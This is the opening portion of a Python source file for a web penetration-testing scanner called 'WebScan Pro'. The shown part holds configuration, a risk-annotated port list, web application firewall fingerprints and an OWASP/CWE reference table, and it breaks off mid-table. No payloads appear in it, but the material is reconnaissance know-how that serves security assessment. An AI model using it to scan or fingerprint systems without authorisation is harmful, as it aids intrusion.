#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# WebScan Pro v15.0 — Professional Penetration Testing Scanner

import sys, os, re, time, socket, ssl, json, datetime, argparse, hashlib, hmac, subprocess, random
import urllib3, requests, threading
from urllib.parse import urlparse, urljoin, quote, parse_qs, urlencode
from concurrent.futures import ThreadPoolExecutor, as_completed
from collections import defaultdict
import base64 as _b64

try:
    from bs4 import BeautifulSoup
    BS4 = True
except ImportError:
    BS4 = False

try:
    from colorama import Fore, Back, Style, init as cinit
    cinit(autoreset=True)
except ImportError:
    class Fore:
        RED=GREEN=YELLOW=CYAN=MAGENTA=BLUE=WHITE=""
        LIGHTRED_EX=LIGHTGREEN_EX=LIGHTYELLOW_EX=LIGHTCYAN_EX=LIGHTMAGENTA_EX=""
    class Style:
        RESET_ALL=BRIGHT=DIM=""

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

VERSION    = "15.0"
TOOL_NAME  = "WebScan Pro"
UA         = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36"
TIMEOUT    = 7
THREADS    = 50
RATE       = 0.0
LOG        = []
FINDINGS   = defaultdict(list)
OPENAPI_ENDPOINTS = []   # populated by openapi_ingest() — shared with scan modules
_lock      = threading.Lock()
_last_req  = [0.0]
START_TIME = time.time()

# ─── Verbosity / Checkpoint globals ───────────────────────────────
VERBOSE         = False
QUIET           = False
CHECKPOINT_FILE = ""
SCAN_STATE      = {"completed_modules": []}

# ─── v11.0: Scope filter + Rate limit globals ──────────────────────
SCAN_SCOPE  = set()   # empty = run all; populated from --scope flag
RATE_DELAY  = 0.0     # seconds between requests (0 = unlimited)

# ─── v9.0 expanded port list (150+) ──────────────────────────────
PORTS_TOP = [
    20,21,22,23,25,43,53,67,68,69,70,79,80,81,88,102,110,111,
    113,119,123,135,137,138,139,143,161,162,179,194,220,
    389,443,445,465,500,502,512,513,514,515,
    520,543,544,546,547,548,554,563,587,
    631,636,666,993,995,
    1080,1194,1433,1434,1521,1723,1900,
    2049,2082,2083,2086,2087,2095,2096,2181,2375,2376,
    3000,3268,3269,3306,3389,3690,4000,4369,4444,4848,
    5000,5001,5432,5555,5900,5985,5986,6379,6443,6666,
    7001,7002,7474,7547,
    8000,8008,8009,8080,8081,8082,8083,8088,8161,8443,8444,
    8500,8800,8888,8983,9000,9001,9042,9090,9092,9200,9300,
    9418,9999,10000,10250,10255,11211,15672,27017,27018,28017,
    47001,49152,50000,50070,61616,
]

PORT_RISK = {
    20:  ("FTP-Data",     "Medium",  "FTP data transfer port"),
    21:  ("FTP",          "Medium",  "Plaintext file transfer — credentials exposed"),
    22:  ("SSH",          "Info",    "Secure shell — check for weak passwords/old keys"),
    23:  ("Telnet",       "Critical","Plaintext protocol — all data visible on network"),
    25:  ("SMTP",         "Medium",  "Mail server — check for open relay"),
    43:  ("WHOIS",        "Low",     "WHOIS service — may reveal internal info"),
    53:  ("DNS",          "Low",     "DNS server — check for zone transfer"),
    69:  ("TFTP",         "High",    "Trivial FTP — no authentication"),
    79:  ("Finger",       "Medium",  "Finger service — user enumeration risk"),
    80:  ("HTTP",         "Low",     "Unencrypted web traffic"),
    102: ("Siemens S7",   "Critical","Industrial control system port — SCADA risk"),
    135: ("RPC",          "High",    "Windows RPC — wormable in some configurations"),
    137: ("NetBIOS-NS",   "High",    "NetBIOS name service — info disclosure"),
    138: ("NetBIOS-DGM",  "High",    "NetBIOS datagram — info disclosure"),
    139: ("NetBIOS",      "High",    "NetBIOS — information disclosure risk"),
    161: ("SNMP",         "High",    "SNMP — may expose system info with default community strings"),
    162: ("SNMP-Trap",    "Medium",  "SNMP trap receiver"),
    389: ("LDAP",         "High",    "LDAP — may allow anonymous query of directory"),
    443: ("HTTPS",        "Info",    "Encrypted web traffic"),
    445: ("SMB",          "Critical","SMB — EternalBlue/WannaCry exploit risk"),
    465: ("SMTPS",        "Low",     "Encrypted SMTP"),
    500: ("IKE",          "Medium",  "VPN IKE — potential VPN attack surface"),
    502: ("Modbus",       "Critical","Industrial Modbus — ICS/SCADA protocol"),
    587: ("SMTP-Submit",  "Low",     "Mail submission"),
    636: ("LDAPS",        "Medium",  "LDAP over SSL"),
    993: ("IMAPS",        "Info",    "Encrypted IMAP"),
    995: ("POP3S",        "Info",    "Encrypted POP3"),
    1080:("SOCKS",        "High",    "SOCKS proxy — may be used to pivot"),
    1194:("OpenVPN",      "Medium",  "OpenVPN service"),
    1433:("MSSQL",        "High",    "SQL Server — check for default credentials"),
    1434:("MSSQL-UDP",    "High",    "SQL Server UDP — may reveal version info"),
    1521:("Oracle DB",    "High",    "Oracle DB — check for default credentials"),
    1723:("PPTP",         "Medium",  "PPTP VPN — known weak encryption"),
    1900:("SSDP/UPnP",    "High",    "UPnP — often exposes internal services"),
    2049:("NFS",          "High",    "NFS — may allow unauthorized file access"),
    2181:("ZooKeeper",    "High",    "ZooKeeper — no auth, full cluster control"),
    2375:("Docker",       "Critical","Docker daemon — unauthenticated API, RCE possible"),
    2376:("Docker-TLS",   "High",    "Docker daemon TLS — check cert validation"),
    3000:("Dev Server",   "Medium",  "Development server — may expose debug info"),
    3268:("LDAP-GC",      "High",    "LDAP Global Catalog — AD info exposure"),
    3306:("MySQL",        "High",    "MySQL — check for default credentials"),
    3389:("RDP",          "High",    "Remote Desktop — brute-force risk"),
    3690:("SVN",          "Medium",  "Subversion — may expose source code"),
    4369:("EPMD",         "High",    "Erlang Port Mapper — RabbitMQ/Erlang exposure"),
    4444:("Meterpreter",  "Critical","Likely backdoor/Meterpreter shell!"),
    4848:("GlassFish",    "High",    "GlassFish admin console — default creds risk"),
    5000:("Dev/UPnP",     "Medium",  "Dev server or UPnP"),
    5432:("PostgreSQL",   "High",    "PostgreSQL — check for default credentials"),
    5555:("ADB",          "Critical","Android Debug Bridge — full device control"),
    5900:("VNC",          "High",    "VNC — often no password"),
    5985:("WinRM-HTTP",   "High",    "Windows Remote Management HTTP"),
    5986:("WinRM-HTTPS",  "High",    "Windows Remote Management HTTPS"),
    6379:("Redis",        "Critical","Redis — no auth by default, RCE possible"),
    6443:("K8s-API",      "Critical","Kubernetes API server — cluster takeover risk"),
    7001:("WebLogic",     "Critical","WebLogic — multiple RCE CVEs"),
    7002:("WebLogic-TLS", "High",    "WebLogic TLS admin port"),
    7474:("Neo4j",        "High",    "Neo4j graph DB — no auth by default"),
    7547:("CWMP",         "High",    "TR-069 CWMP — ISP router management, exploitable"),
    8009:("AJP",          "Critical","Apache AJP — Ghostcat vulnerability (CVE-2020-1938)"),
    8080:("HTTP-Alt",     "Low",     "Alternative HTTP port"),
    8161:("ActiveMQ",     "High",    "ActiveMQ admin — default creds admin/admin"),
    8443:("HTTPS-Alt",    "Low",     "Alternative HTTPS port"),
    8888:("Jupyter",      "Critical","Jupyter Notebook — often no auth, RCE via notebooks"),
    8983:("Solr",         "High",    "Apache Solr — data exposure and RCE risk"),
    9000:("SonarQube",    "Medium",  "SonarQube or PHP-FPM"),
    9042:("Cassandra",    "High",    "Cassandra DB — no auth by default"),
    9092:("Kafka",        "High",    "Apache Kafka — no auth, message interception"),
    9200:("Elasticsearch","Critical","Elasticsearch — no auth, data exposure"),
    9300:("Elasticsearch","High",    "Elasticsearch node communication"),
    10000:("Webmin",      "High",    "Webmin admin — CVE history, brute-force risk"),
    10250:("Kubelet",     "Critical","Kubernetes Kubelet API — container RCE"),
    10255:("Kubelet-RO",  "High",    "Kubernetes Kubelet read-only API"),
    11211:("Memcached",   "Critical","Memcached — no auth, amplification DDoS"),
    15672:("RabbitMQ",    "High",    "RabbitMQ management UI — default guest/guest"),
    27017:("MongoDB",     "Critical","MongoDB — no auth by default, data exposure"),
    27018:("MongoDB",     "High",    "MongoDB shard server"),
    28017:("MongoDB-Web", "High",    "MongoDB web status interface"),
    47001:("WinRM",       "High",    "Windows Remote Management"),
    50000:("SAP",         "High",    "SAP ICM — check for default credentials"),
    50070:("Hadoop",      "High",    "Hadoop NameNode — data exposure"),
    61616:("ActiveMQ",    "High",    "ActiveMQ broker — exploitable, default creds"),
}

# ─── v9.0 expanded WAF signatures (30+) ──────────────────────────
WAF_SIGS_GLOBAL = {
    "Cloudflare":      ["cloudflare","cf-ray","__cfduid","cf-cache-status","cloudflare-nginx"],
    "AWS WAF":         ["awselb","x-amzn-requestid","aws-waf","x-amzn-trace-id"],
    "Akamai":          ["akamai","akamai-ghost","x-akamai","x-check-cacheable"],
    "Sucuri":          ["sucuri","x-sucuri-id","x-sucuri-cache","x-sucuri-block"],
    "ModSecurity":     ["mod_security","modsecurity","NOYB","x-modsecurity"],
    "Imperva Incapsula":["imperva","incapsula","visid_incap","incap_ses"],
    "F5 BIG-IP":       ["f5-bigip","bigipserver","x-cnection","x-wa-info"],
    "Barracuda":       ["barracuda","barra_counter_session","barracudawaf"],
    "Wordfence":       ["wordfence","wfvt_","wordfence_verifiedhuman"],
    "Nginx WAF/NAXSI": ["x-nginx-waf","naxsi","x-naxsi-sig"],
    "Fortinet FortiWeb":["fortiwafsid","x-fw-debug"],
    "Citrix NetScaler": ["ns_af","citrix_ns_id","nf_"],
    "DenyAll rWeb":     ["sessioncookie","x-denyall"],
    "Distil Networks":  ["x-distil-cs","distil_RID"],
    "Dyn Web App Firewall":["x-dyn-waf"],
    "EdgeCast WAF":     ["x-ec-custom-error"],
    "Fastly WAF":       ["x-fastly-request-id","fastly-restarts"],
    "Palo Alto":        ["x-pan-waf"],
    "Radware AppWall":  ["x-sl-compstate","rdwr"],
    "SiteLock TrueShield":["x-sitelock-","sitelock-"],
    "StackPath WAF":    ["x-sp-waf","stackpath"],
    "Varnish":          ["x-varnish","via: 1.1 varnish","x-cache: hit"],
    "Wallarm":          ["x-wallarm-node","wallarm"],
    "Alibaba Cloud Shield":["ali-cdn","x-swift","x-nws-log-uuid"],
    "Tencent Cloud WAF":["x-safe-tencent","tencentwaf"],
    "Yundun WAF":       ["yundun","yunsuo"],
    "Comodo WAF":       ["protected_by_comodo","comodo"],
    "BitNinja":         ["x-bitninja","bitninja"],
    "Reblaze":          ["x-reblaze-protection"],
    "Azure Front Door": ["x-azure-ref","x-fd-healthprobe","x-ms-ref"],
    "Zscaler":          ["zscaler","zscloud"],
}

SEV_COLOR = {
    "Critical": Fore.RED + Style.BRIGHT,
    "High":     Fore.LIGHTRED_EX,
    "Medium":   Fore.YELLOW,
    "Low":      Fore.LIGHTCYAN_EX,
    "Info":     Fore.CYAN,
}
SEV_ICON  = {"Critical":"💀","High":"🔴","Medium":"🟡","Low":"🔵","Info":"⚪"}
SEV_SCORE = {"Critical":10,"High":7,"Medium":4,"Low":2,"Info":0}

# ─── OWASP / CWE / CVSS / Business-Impact reference per category ──
CAT_META = {
    "sqli":{"owasp":"A03:2021","owasp_name":"Injection","cwe":"CWE-89","cvss":9.8,
        "biz": "An attacker can read, modify, or delete your ENTIRE database including user accounts, passwords, and payment records. This is the most dangerous web vulnerability.","wstg": "WSTG-INPV-05","asvs": "ASVS-5.3.4"},
    "xss":{"owasp":"A03:2021","owasp_name":"Injection","cwe":"CWE-79","cvss":6.1,
        "biz": "An attacker can hijack user sessions, steal login cookies, redirect users to phishing pages, and perform actions on behalf of logged-in users.","wstg": "WSTG-CLNT-01","asvs": "ASVS-5.3.3"},
    "lfi":{"owasp":"A01:2021","owasp_name":"Broken Access Control","cwe":"CWE-22","cvss":8.1,
        "biz": "An attacker can read sensitive server files: /etc/passwd, SSH private keys, database credentials in config files, and application source code.","wstg": "WSTG-ATHZ-01","asvs": "ASVS-5.3.12"},
    "ssrf":{"owasp":"A10:2021","owasp_name":"Server-Side Request Forgery","cwe":"CWE-918","cvss":8.8,
        "biz": "An attacker can use your server to scan internal networks, steal AWS/GCP cloud credentials via metadata API, and reach internal services not meant to be public.","wstg": "WSTG-INPV-19","asvs": "ASVS-5.3.17"},
    "xxe":{"owasp":"A04:2021","owasp_name":"Insecure Design","cwe":"CWE-611","cvss":7.5,
        "biz": "An attacker can read sensitive files from the server or cause denial of service through XML entity expansion (Billion Laughs attack).","wstg": "WSTG-INPV-07","asvs": "ASVS-5.5.2"},
    "cors":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-942","cvss":6.5,
        "biz": "Malicious websites can make authenticated API requests on behalf of your logged-in users and steal their sensitive data or perform actions without consent.","wstg": "WSTG-CLNT-07","asvs": "ASVS-14.5.3"},
    "csrf":{"owasp":"A01:2021","owasp_name":"Broken Access Control","cwe":"CWE-352","cvss":6.5,
        "biz": "An attacker can trick logged-in users into changing passwords, making purchases, transferring funds, or deleting account data without the user knowing.","wstg": "WSTG-SESS-05","asvs": "ASVS-4.2.2"},
    "redirect":{"owasp":"A01:2021","owasp_name":"Broken Access Control","cwe":"CWE-601","cvss":5.4,
        "biz": "Users can be redirected from your trusted domain to malicious phishing sites, damaging brand trust and enabling credential theft at scale.","wstg": "WSTG-CLNT-04","asvs": "ASVS-5.1.5"},
    "headers":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-693","cvss":5.3,
        "biz": "Missing security headers allow browser-based attacks like clickjacking, MIME-type confusion, and XSS to succeed even if application code is otherwise secure.","wstg": "WSTG-CONF-07","asvs": "ASVS-14.4.1"},
    "cookies":{"owasp":"A02:2021","owasp_name":"Cryptographic Failures","cwe":"CWE-614","cvss":5.9,
        "biz": "Session cookies without proper security flags can be stolen via network interception or malicious JavaScript injection, leading to account takeover.","wstg": "WSTG-SESS-02","asvs": "ASVS-3.4.1"},
    "ssl":{"owasp":"A02:2021","owasp_name":"Cryptographic Failures","cwe":"CWE-295","cvss":5.9,
        "biz": "Without valid HTTPS, all traffic between users and the server is unencrypted. Attackers on the same network can read passwords, payment data, and private messages.","wstg": "WSTG-CRYP-01","asvs": "ASVS-9.1.1"},
    "sensitive":{"owasp":"A01:2021","owasp_name":"Broken Access Control","cwe":"CWE-538","cvss":7.5,
        "biz": "Exposed backup or configuration files can reveal database credentials, API keys, and application source code to any visitor — no technical skill required.","wstg": "WSTG-CONF-10","asvs": "ASVS-8.3.4"},
    "methods":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-650","cvss":5.3,
        "biz": "Dangerous HTTP methods like PUT and DELETE allow attackers to upload malicious files or delete web content without any authentication.","wstg": "WSTG-CONF-06","asvs": "ASVS-14.5.1"},
    "privesc":{"owasp":"A01:2021","owasp_name":"Broken Access Control","cwe":"CWE-284","cvss":8.1,
        "biz": "Exposed admin interfaces, debug panels, or API schemas allow attackers to escalate privileges, access sensitive data, or take full control of the application.","wstg": "WSTG-ATHZ-01","asvs": "ASVS-4.1.1"},
    "ports":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-200","cvss":5.3,
        "biz": "Each exposed network service increases the attack surface. Services like MongoDB, Redis, and Elasticsearch are especially dangerous when accessible from the internet.","wstg": "WSTG-INFO-07","asvs": "ASVS-14.2.3"},
    "dirs":{"owasp":"A01:2021","owasp_name":"Broken Access Control","cwe":"CWE-548","cvss":5.3,
        "biz": "Hidden admin directories or backup folders may expose sensitive functionality, archived files with credentials, or legacy code with known vulnerabilities.","wstg": "WSTG-CONF-04","asvs": "ASVS-8.3.4"},
    "waf":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-200","cvss":0.0,
        "biz": "WAF configuration directly impacts the feasibility of automated attacks against your application.","wstg": "WSTG-CONF-07","asvs": "ASVS-14.4.1"},
    "subdomains":{"owasp":"A01:2021","owasp_name":"Broken Access Control","cwe":"CWE-200","cvss":0.0,
        "biz": "Each subdomain may host outdated applications or services with weaker security controls than the main domain.","wstg": "WSTG-INFO-04","asvs": "ASVS-14.2.3"},
    "tech":{"owasp":"A06:2021","owasp_name":"Vulnerable and Outdated Components","cwe":"CWE-200","cvss":0.0,
        "biz": "Identified technologies reveal version information that attackers use to find specific publicly known exploits (CVEs) targeting your exact stack.","wstg": "WSTG-INFO-02","asvs": "ASVS-14.2.1"},
    "ssti":{"owasp":"A03:2021","owasp_name":"Injection","cwe":"CWE-94","cvss":9.8,
        "biz": "Server-side code execution via template injection gives attackers FULL control of the server — read files, execute OS commands, pivot to internal networks, and install backdoors.","wstg": "WSTG-INPV-18","asvs": "ASVS-5.3.17"},
    "cmdi":{"owasp":"A03:2021","owasp_name":"Injection","cwe":"CWE-78","cvss":10.0,
        "biz": "An attacker can execute arbitrary operating system commands with the web server's privileges — reading /etc/passwd, stealing files, creating backdoors, and taking full server control.","wstg": "WSTG-INPV-12","asvs": "ASVS-5.3.8"},
    "jwt":{"owasp":"A02:2021","owasp_name":"Cryptographic Failures","cwe":"CWE-347","cvss":8.1,
        "biz": "Weak or misconfigured JWT tokens allow attackers to forge authentication tokens, escalate to admin, and access any user's account without knowing their password.","wstg": "WSTG-SESS-10","asvs": "ASVS-3.5.3"},
    "ratelimit":{"owasp":"A07:2021","owasp_name":"Identification and Authentication Failures","cwe":"CWE-307","cvss":7.5,
        "biz": "Without rate limiting, attackers can run automated brute-force attacks trying thousands of password combinations per minute until a valid login is found.","wstg": "WSTG-ATHN-03","asvs": "ASVS-2.2.1"},
    "authn_bypass":{"owasp":"A07:2021","owasp_name":"Identification and Authentication Failures","cwe":"CWE-287","cvss":9.8,
        "biz": "Authentication bypass gives an attacker full access to the application without valid credentials — accessing admin panels, user data, and all restricted functionality.","wstg": "WSTG-ATHN-01","asvs": "ASVS-2.1.1"},
    "graphql":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-200","cvss":5.3,
        "biz": "Exposed GraphQL introspection and unbounded queries allow attackers to map the entire API schema, discover hidden endpoints, and amplify brute-force attacks through batch queries.","wstg": "WSTG-INPV-11","asvs": "ASVS-13.1.1"},
    "post_inject":{"owasp":"A03:2021","owasp_name":"Injection","cwe":"CWE-89","cvss":9.0,
        "biz": "POST body parameters are equally vulnerable to injection as GET params. Attackers can submit malicious payloads via forms, API calls, and JSON bodies to trigger SQL injection, XSS, or command injection.","wstg": "WSTG-INPV-05","asvs": "ASVS-5.3.4"},
    "stored_xss":{"owasp":"A03:2021","owasp_name":"Injection","cwe":"CWE-79","cvss":8.0,
        "biz": "Stored XSS persists in the database and executes in every user's browser who views the page — no interaction needed from the attacker. This enables mass session hijacking, defacement, and malware distribution.","wstg": "WSTG-INPV-02","asvs": "ASVS-5.3.3"},
    "hostheader":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-20","cvss":6.1,
        "biz": "Host header injection can poison password reset emails (sending them to attacker-controlled domains), poison server-side caches, or bypass virtual host-based authentication.","wstg": "WSTG-INPV-17","asvs": "ASVS-5.3.2"},
    "crlf":{"owasp":"A03:2021","owasp_name":"Injection","cwe":"CWE-93","cvss":6.1,
        "biz": "CRLF injection allows an attacker to inject arbitrary HTTP headers or split HTTP responses — enabling cookie injection, XSS via crafted response headers, and cache poisoning.","wstg": "WSTG-INPV-15","asvs": "ASVS-5.3.2"},
    "idor":{"owasp":"A01:2021","owasp_name":"Broken Access Control","cwe":"CWE-639","cvss":8.1,
        "biz": "IDOR allows attackers to access any user's data by simply changing an ID number in a URL — exposing all user accounts, orders, messages, and sensitive records without any authentication bypass.","wstg": "WSTG-ATHZ-04","asvs": "ASVS-4.2.1"},
    "subdomain_takeover":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-116","cvss":8.1,
        "biz": "Subdomain takeover allows an attacker to serve content from your trusted domain — enabling highly credible phishing attacks, session cookie theft (if cookies scope to the domain), and brand damage.","wstg": "WSTG-CONF-10","asvs": "ASVS-14.2.3"},
    "dns_axfr":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-200","cvss":7.5,
        "biz": "DNS zone transfer exposes your complete internal infrastructure map — all hostnames, IP addresses, and service locations — dramatically reducing attacker reconnaissance time.","wstg": "WSTG-INFO-06","asvs": "ASVS-14.2.3"},
    "smuggling":{"owasp":"A02:2021","owasp_name":"Cryptographic Failures","cwe":"CWE-444","cvss":8.1,
        "biz": "HTTP request smuggling allows attackers to inject requests that appear to come from other users, bypass security controls, hijack sessions, and perform actions as other users on shared infrastructure.","wstg": "WSTG-INPV-13","asvs": "ASVS-14.5.1"},
    # Phase 2b — v10.0
    "oauth2":{"owasp":"A07:2021","owasp_name":"Identification and Authentication Failures","cwe":"CWE-287","cvss":8.8,
        "biz": "OAuth 2.0 misconfiguration allows attackers to steal authorization codes, perform CSRF attacks against the OAuth flow, or redirect tokens to attacker-controlled endpoints.","wstg": "WSTG-ATHN-06","asvs": "ASVS-2.5.5"},
    "hpp":{"owasp":"A03:2021","owasp_name":"Injection","cwe":"CWE-235","cvss":6.5,
        "biz": "HTTP Parameter Pollution can bypass WAF rules, inject malicious values into duplicate parameters, and exploit server inconsistency in parameter parsing to perform injection attacks.","wstg": "WSTG-INPV-04","asvs": "ASVS-5.1.1"},
    "cache_poison":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-345","cvss":8.1,
        "biz": "Web cache poisoning allows attackers to serve malicious content to all users who receive the poisoned cached response — enabling mass XSS, redirects, and credential theft at CDN scale.","wstg": "WSTG-CONF-07","asvs": "ASVS-14.5.2"},
    "proto_poll":{"owasp":"A03:2021","owasp_name":"Injection","cwe":"CWE-1321","cvss":8.1,
        "biz": "Prototype pollution enables attackers to inject properties into JavaScript Object prototypes — leading to property overwriting, denial of service, and potentially remote code execution in Node.js.","wstg": "WSTG-CLNT-10","asvs": "ASVS-5.3.17"},
    "deserial":{"owasp":"A08:2021","owasp_name":"Software and Data Integrity Failures","cwe":"CWE-502","cvss":9.8,
        "biz": "Insecure deserialization allows attackers to craft malicious serialized objects that execute arbitrary code when deserialized — often achieving remote code execution with server-level privileges.","wstg": "WSTG-INPV-11","asvs": "ASVS-5.5.3"},
    "api_sec":{"owasp":"A01:2021","owasp_name":"Broken Access Control","cwe":"CWE-284","cvss":8.8,
        "biz": "API mass assignment and BOLA (Broken Object Level Authorization) allow attackers to escalate privileges by assigning admin roles, access any object by ID, and modify other users' data.","wstg": "WSTG-ATHZ-01","asvs": "ASVS-4.2.1"},
    "biz_logic":{"owasp":"A04:2021","owasp_name":"Insecure Design","cwe":"CWE-840","cvss":7.5,
        "biz": "Business logic flaws allow attackers to manipulate prices, bypass purchase flows, exploit negative quantities, and perform actions the application logic was not designed to allow.","wstg": "WSTG-BUSL-01","asvs": "ASVS-15.1.1"},
    # Phase 2c — v11.0
    "websocket":{"owasp":"A07:2021","owasp_name":"Identification and Authentication Failures","cwe":"CWE-345","cvss":7.5,
        "biz": "WebSocket security flaws allow attackers to hijack authenticated WebSocket sessions via Cross-Site WebSocket Hijacking (CSWSH) or access unencrypted ws:// connections for data interception.","wstg": "WSTG-CLNT-10","asvs": "ASVS-13.5.1"},
    "saml":{"owasp":"A07:2021","owasp_name":"Identification and Authentication Failures","cwe":"CWE-287","cvss":9.1,
        "biz": "SAML misconfiguration allows attackers to bypass authentication entirely via XML signature wrapping or XXE injection in SAML assertions — gaining admin access without valid credentials.","wstg": "WSTG-ATHN-06","asvs": "ASVS-2.5.5"},
    "otp_bypass":{"owasp":"A07:2021","owasp_name":"Identification and Authentication Failures","cwe":"CWE-307","cvss":8.8,
        "biz": "2FA/OTP bypass vulnerabilities allow attackers to brute-force 6-digit OTP codes, reuse previously valid codes, or manipulate response values — completely defeating two-factor authentication.","wstg": "WSTG-ATHN-06","asvs": "ASVS-2.8.1"},
    "path_norm":{"owasp":"A01:2021","owasp_name":"Broken Access Control","cwe":"CWE-22","cvss":7.5,
        "biz": "Path normalization bypass allows attackers to access admin-only or blocked endpoints by using URL encoding, double slashes, or Unicode to confuse the security layer.","wstg": "WSTG-ATHZ-01","asvs": "ASVS-5.3.12"},
    "email_inject":{"owasp":"A03:2021","owasp_name":"Injection","cwe":"CWE-93","cvss":6.5,
        "biz": "Email header injection allows attackers to add CC/BCC recipients to your contact forms — using your mail server as a spam relay and potentially impersonating your domain.","wstg": "WSTG-INPV-10","asvs": "ASVS-5.3.2"},
    "dep_confusion":{"owasp":"A06:2021","owasp_name":"Vulnerable and Outdated Components","cwe":"CWE-427","cvss":7.5,
        "biz": "Dependency confusion allows attackers to publish malicious packages with the same name as your internal packages — which may be automatically installed instead of your private ones during CI/CD builds.","wstg": "WSTG-CONF-10","asvs": "ASVS-14.2.1"},
    "dom_xss":{"owasp":"A03:2021","owasp_name":"Injection","cwe":"CWE-79","cvss":7.5,
        "biz": "DOM-based XSS occurs entirely in the browser — the payload never touches the server. Attackers use URL fragments, postMessage, or other browser APIs to inject malicious scripts that steal sessions and data.","wstg": "WSTG-CLNT-01","asvs": "ASVS-5.3.3"},
    "ip_info":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-200","cvss":0.0,
        "biz": "IP and geolocation information reveals hosting infrastructure details useful in targeted attacks.","wstg": "WSTG-INFO-07","asvs": "ASVS-14.2.3"},
    # Phase 1 OSINT — v11.3
    "osint_email":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-200","cvss":5.3,
        "biz": "Exposed email addresses enable targeted phishing, credential stuffing, and social engineering attacks against staff and administrators.","wstg": "WSTG-INFO-01","asvs": "ASVS-8.3.4"},
    "osint_dns":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-16","cvss":7.5,
        "biz": "Missing DMARC/SPF/DKIM records allow attackers to send spoofed emails from your domain — enabling highly credible phishing campaigns that bypass spam filters.","wstg": "WSTG-INFO-06","asvs": "ASVS-9.1.4"},
    "osint_dorks":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-200","cvss":0.0,
        "biz": "Google dorks reveal files, login panels, error pages, and sensitive paths indexed by search engines and accessible to any attacker without authentication.","wstg": "WSTG-INFO-01","asvs": "ASVS-8.3.4"},
    "osint_breach":{"owasp":"A07:2021","owasp_name":"Identification and Authentication Failures","cwe":"CWE-359","cvss":8.1,
        "biz": "Previously breached credentials may still be in active use. Attackers use breach databases to perform credential stuffing against your login endpoints.","wstg": "WSTG-ATHN-07","asvs": "ASVS-2.1.5"},
    "osint_github":{"owasp":"A02:2021","owasp_name":"Cryptographic Failures","cwe":"CWE-312","cvss":9.0,
        "biz": "Hardcoded API keys, passwords, and tokens in public repositories give attackers direct access to cloud infrastructure, databases, and third-party services without any hacking required.","wstg": "WSTG-CONF-10","asvs": "ASVS-14.2.1"},
    "osint_js":{"owasp":"A02:2021","owasp_name":"Cryptographic Failures","cwe":"CWE-312","cvss":7.5,
        "biz": "JavaScript files often contain hardcoded API keys, internal endpoint URLs, and authentication tokens that are visible to anyone who views your page source.","wstg": "WSTG-INFO-05","asvs": "ASVS-8.3.4"},
    "default_creds":{"owasp":"A07:2021","owasp_name":"Identification and Authentication Failures","cwe":"CWE-521","cvss":9.8,
        "biz": "Default or weak credentials on admin panels give attackers immediate full access to the application, server, and database without any exploitation required.","wstg": "WSTG-ATHN-07","asvs": "ASVS-2.1.5"},
    "srv_hardening":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-16","cvss":7.5,
        "biz": "Exposed server internals, CGI vulnerabilities, WebDAV, and backup files allow attackers to enumerate technology stack, upload files, or execute remote commands.","wstg": "WSTG-CONF-02","asvs": "ASVS-14.2.2"},
    "info_disclosure":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-200","cvss":5.3,
        "biz": "Internal IP addresses, stack traces, debug output, and sensitive comments in HTML reduce attacker effort significantly by revealing internal architecture and credentials.","wstg": "WSTG-INFO-05","asvs": "ASVS-8.3.4"},
    "zap_passive":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-16","cvss":4.3,
        "biz": "Insecure form actions, missing cache headers, autocomplete on passwords, and mixed content create attack surfaces for credential theft, cache poisoning, and downgrade attacks.","wstg": "WSTG-CONF-07","asvs": "ASVS-14.4.1"},
    "cloud_bucket":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-312","cvss":7.5,"wstg":"WSTG-CONF-10","asvs":"V14.4","biz":"Cloud storage misconfiguration exposing sensitive files or allowing public write access"},
"mass_assignment":{"owasp":"A08:2021","owasp_name":"Software and Data Integrity Failures","cwe":"CWE-915","cvss":7.5,"wstg":"WSTG-BUSL-08","asvs":"V13.3","biz":"Mass assignment allows attackers to set unauthorized model attributes"},
"acct_takeover":{"owasp":"A07:2021","owasp_name":"Identification and Authentication Failures","cwe":"CWE-284","cvss":9.1,"wstg":"WSTG-ATHN-06","asvs":"V2.9","biz":"Account takeover exposes user data and enables impersonation or fraud"},
"redos":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-1333","cvss":5.3,"wstg":"WSTG-BUSL-09","asvs":"V12.3","biz":"ReDoS causes denial of service via catastrophic regex backtracking"},
"clickjacking":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-1021","cvss":4.3,"wstg":"WSTG-CLNT-09","asvs":"V14.4","biz":"Clickjacking tricks users into unintended actions via hidden iframe overlays"},
"jsonp_inject":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-345","cvss":6.5,"wstg":"WSTG-CLNT-11","asvs":"V13.2","biz":"JSONP injection enables cross-origin data theft without CORS restrictions"},
"css_inject":{"owasp":"A03:2021","owasp_name":"Injection","cwe":"CWE-74","cvss":5.4,"wstg":"WSTG-CLNT-05","asvs":"V5.3","biz":"CSS injection enables data exfiltration or UI manipulation via style attributes"},
